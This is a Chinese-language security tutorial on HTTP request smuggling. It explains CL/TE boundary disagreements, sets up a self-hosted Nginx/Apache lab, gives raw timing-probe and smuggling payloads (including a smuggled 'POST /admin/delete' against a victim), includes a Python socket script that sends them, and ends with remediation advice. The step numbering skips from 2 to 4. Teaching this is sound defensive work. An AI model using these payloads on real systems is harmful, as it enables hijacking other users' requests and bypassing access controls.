HTTP 请求走私
========================================

本节导学
----------------------------------------
- 学完能做到：判断一个站点前后端是否对“报文边界”理解不一致，用时间延迟探测 CL.TE 与 TE.CL，再在自己的实验环境里把一条请求“塞”进下一个用户的请求里。
- 前置知识：HTTP/1.1 报文结构、``Content-Length`` 与 ``Transfer-Encoding: chunked`` 的语义（见 basic/web）。
- 真实工作中的位置：请求走私是协议层问题，能绕过所有应用层鉴权、命中其他用户的请求、污染缓存。它也是“WAF 与后端看法不同”这类问题的原型。

原理
----------------------------------------
HTTP/1.1 给了两种描述“报文到哪里结束”的方式：``Content-Length`` 说明正文有多少字节，``Transfer-Encoding: chunked`` 说明正文是分块发送、以 0 长度块结束。规范要求两者不能同时出现；但现实里前端与后端常常各信一个，于是同一串字节被切成了不同的请求。

类比：两个人接力传话，第一个人按“句号”断句，第二个人按“换行”断句。中间那句“顺便去开门”在第一个人眼里是上一句的一部分，在第二个人眼里是新的一句指令。

因果链：
1. 前端（Nginx、CDN、负载均衡）与后端（Tomcat、Node、Gunicorn）对 CL/TE 的优先级或容错不同。
2. 前端按自己的理解确定请求边界，把“一条连接上的字节流”转发给后端。
3. 后端按另一种理解重新切分，多出来的字节被当成了“下一个请求”的开头。
4. 下一个请求属于别的用户——于是攻击者能改写别人的请求，或让自己的前缀粘在别人的请求前面。

分类与判断
----------------------------------------
按组合分（前端的取值 → 后端的取值）：
- CL.TE：前端用 ``Content-Length``，后端用 ``Transfer-Encoding``。
- TE.CL：前端用 ``Transfer-Encoding``，后端用 ``Content-Length``。
- TE.TE：两头都支持 TE，但其中一个能被诱导而忽略它（混淆头名）。
- CL.CL：两头都用 CL，但取了不同的那一个。例如 ``Content-Length: 8`` 与 ``Content-Length: 7`` 并存时，多出的字节会变成 ``aGET / HTTP/1.1`` 的开头；观察点永远是下一条请求的响应。
- H2.CL / H2.TE：HTTP/2 前端把请求降级成 HTTP/1.1 时，把 H2 的伪头与 1.1 的头混用。

判据：同一条连接上连发两条请求，第二条的响应与单独发时不同（错位、404、或延迟），就说明边界被切歪了。

前置知识速查
----------------------------------------
1. 分块编码格式：``<十六进制长度>\r\n<数据>\r\n``，以 ``0\r\n\r\n`` 结束。
2. 优先级：RFC 7230 规定 ``Transfer-Encoding`` 出现时忽略 ``Content-Length``；但很多实现在“两者都有”时直接拒绝，或只认其中一个。
3. 头的写法变体：``Transfer-Encoding``、``Transfer-encoding``、``Transfer-Encoding : chunked``、``Transfer-Encoding: chunked, identity``、``Transfer-Encoding: xchunked``。忽略规则不同就是 TE.TE 的入口。
4. 连接复用：走私依赖 keep-alive。关掉复用（``Connection: close``）就看不到效果。
5. 抓包要能发原始字节：Burp 的 Repeater 会“修正”报文，必要时用下面的 Python 脚本直发。

环境准备
----------------------------------------
自建一个“前端 Nginx、后端 Apache”的最小环境，两者对 CL/TE 的处理不同：

::

    # docker-compose.yml：front 用 nginx:1.20，back 用 httpd:2.4，端口 PORT:80
    # nginx.conf 关键片段：proxy_pass http://back:80; proxy_http_version 1.1;
    events {}
    http {
      server {
        listen 80;
        location / { proxy_pass http://back:80; proxy_http_version 1.1; }
      }
    }

启动后先确认基线：``curl -v http://TARGET/`` 正常，``curl -v -H "Connection: close" http://TARGET/`` 也正常。

分步实操
----------------------------------------
Step 1：确认连接可复用
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：走私只在复用连接上生效，先确认前端不会强制关连接。

::

    curl -sv http://TARGET/ http://TARGET/ 2>&1 | grep -i "re-using\|connection"

应看到：出现 ``Re-using existing connection``。
判读：连不上或不复用就先解决环境，别急着构造 payload。

Step 2：时间延迟探测
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：让一端“等一个永远不来的块”，看响应是否变慢。上面是 CL.TE 探针，下面是 TE.CL 探针。

::

    # CL.TE：后端按 TE 解析，等后续块；前端按 CL 只转发 4 字节
    POST / HTTP/1.1
    Host: TARGET
    Content-Length: 4
    Transfer-Encoding: chunked

    1
    A
    0

    # TE.CL：前端按 TE 截断，后端按 CL 继续读 6 个字节
    POST / HTTP/1.1
    Host: TARGET
    Content-Length: 6
    Transfer-Encoding: chunked

    0

    X

应看到：其中一个请求挂起数秒后超时。
判读：延迟稳定复现就是对应组合；两边都正常说明前端做了规范化（有的 CDN 直接拒掉双头），这时试混淆头名：``Transfer-encoding: chunked``、``Transfer-Encoding: chunked, identity``。

Step 4：CL.TE 走私一次完整攻击
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：把自己的“前缀”塞进别人的请求里。

::

    POST / HTTP/1.1
    Host: TARGET
    Content-Length: 120
    Transfer-Encoding: chunked

    0

    POST /admin/delete HTTP/1.1
    Host: TARGET
    Content-Length: 20
    Content-Type: application/x-www-form-urlencoded

    user=victim&x=1

应看到：紧随其后的那条“正常请求”（例如某个用户浏览页面）实际执行的是 ``POST /admin/delete``。
判读：后端把 ``0\r\n\r\n`` 当作本次请求结束，剩下的字节成了下一条请求的开头。用两条连接验证：连接 1 发毒包，连接 2 发普通请求，看连接 2 返回什么。

Step 5：TE.CL 变体
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：与上一步相反，让前端按 TE 切、后端按 CL 读。

::

    POST / HTTP/1.1
    Host: TARGET
    Content-Length: 4
    Transfer-Encoding: chunked

    5c
    GPOST / HTTP/1.1
    Host: TARGET
    Content-Length: 15

    x=1
    0

应看到：下一条请求变成 ``GPOST / HTTP/1.1``，服务端返回 405 或错误页。
判读：``5c`` 是十六进制长度（92），后端按 CL=4 只读 ``5c\r\n`` 就认为请求结束，剩下的成为下一条。看到 405 说明“方法被换了”这一层已经成立。

Step 6：用原始字节精确发送
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：图形化工具会改写报文，用脚本保证字节完全一致。

::

    import socket
    HOST, PORT = "TARGET_IP", PORT
    body = b"0\r\n\r\nPOST /admin/delete HTTP/1.1\r\nHost: TARGET\r\nContent-Length: 20\r\n\r\nuser=victim&x=1"
    req = (b"POST / HTTP/1.1\r\nHost: TARGET\r\n"
           b"Content-Length: " + str(len(body)).encode() + b"\r\n"
           b"Transfer-Encoding: chunked\r\n\r\n") + body
    s = socket.create_connection((HOST, PORT))
    s.sendall(req)
    s.sendall(b"GET / HTTP/1.1\r\nHost: TARGET\r\n\r\n")   # 紧接着的正常请求
    print(s.recv(4096))
    print(s.recv(4096))

应看到：第二次 ``recv`` 返回的是被污染后的结果。
判读：脚本里 ``\r\n`` 必须是真的 CRLF；把两次 ``sendall`` 之间的间隔调小（同一条连接、连发）才能命中复用。

验证与判读
----------------------------------------
成功的证据链：延迟探测稳定（边界确实不同）→ 下一条请求被改写或返回异常 → 影响可复现（换连接、换时间点仍成立）。
失败时先查三件事：连接是否被前端强制关闭或负载均衡打散（每次请求到不同后端）、前端是否规范化了双头（试混淆写法）、后端是否已经按“拒绝二义性报文”修过。

常见坑
----------------------------------------
- Burp Repeater 里跑不通、脚本能跑通：Repeater 会重算 ``Content-Length``，报文字节被改了。
- 只有自己这一条连接出问题：走私影响的是“下一个用户”，必须两条连接配合验证。
- 延迟不稳定：后端线程池满、超时阈值不同都会干扰，多测几次取稳定值。
- 一切正常但 404 送到首页：前端按 Host 分流，毒包里的 ``Host`` 要写成目标站点的真实 Host。
- 忽略 HTTP/2：前端支持 H2 时，降级过程中的 H2.CL 变体比 1.1 更容易成功。

练习
----------------------------------------
1. 在自建环境里复现 CL.TE 的延迟探测，并给出三次测量的耗时。
2. 用两条连接演示“连接 2 的请求被连接 1 污染”，写出完整脚本与输出。
3. 把 TE.CL 的 payload 改成“让下一条请求打到 ``/admin`` 并带上你自己的参数”。
4. 给前端加一条“拒绝同时含 CL 与 TE 的请求”的规则，再说明为什么仅靠前端还不够。
5. 说明 CL.CL 与 CL.TE 在判断方法上的区别，为什么前者不能只看本条请求的响应。

小结
----------------------------------------
原理是“前后端对报文边界的理解不同”，判据是“延迟 + 下一条请求被改写”，动作是“确认复用 → 延迟探测 → 构造前缀 → 两条连接验证”。
修复主线：前后端统一规范化、拒绝二义性报文、升级到 HTTP/2 端到端或在边界处重建请求。

参考链接
----------------------------------------
- `PortSwigger HTTP request smuggling <https://portswigger.net/web-security/request-smuggling>`_
- `RFC 7230（报文语法与路由） <https://tools.ietf.org/html/rfc7230>`_
- `HTTP Desync Attacks（Black Hat USA 2019） <https://portswigger.net/research/http-desync-attacks-request-smuggling-reborn>`_
